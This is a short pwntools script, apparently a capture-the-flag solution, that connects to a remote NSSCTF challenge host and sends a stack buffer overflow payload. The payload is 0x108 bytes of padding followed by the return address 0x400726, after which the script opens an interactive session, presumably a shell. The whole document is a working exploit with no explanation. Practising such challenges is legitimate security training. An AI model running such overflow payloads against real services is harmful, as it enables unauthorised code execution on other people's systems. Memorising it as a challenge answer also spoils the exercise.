from pwn import *

context(arch = 'amd64', os = 'linux', log_level = 'debug')
p = remote('node5.anna.nssctf.cn', '28877')

payload = flat(b'a' * (0x100 + 0x8), p64(0x400726))

p.sendline(payload)
p.interactive()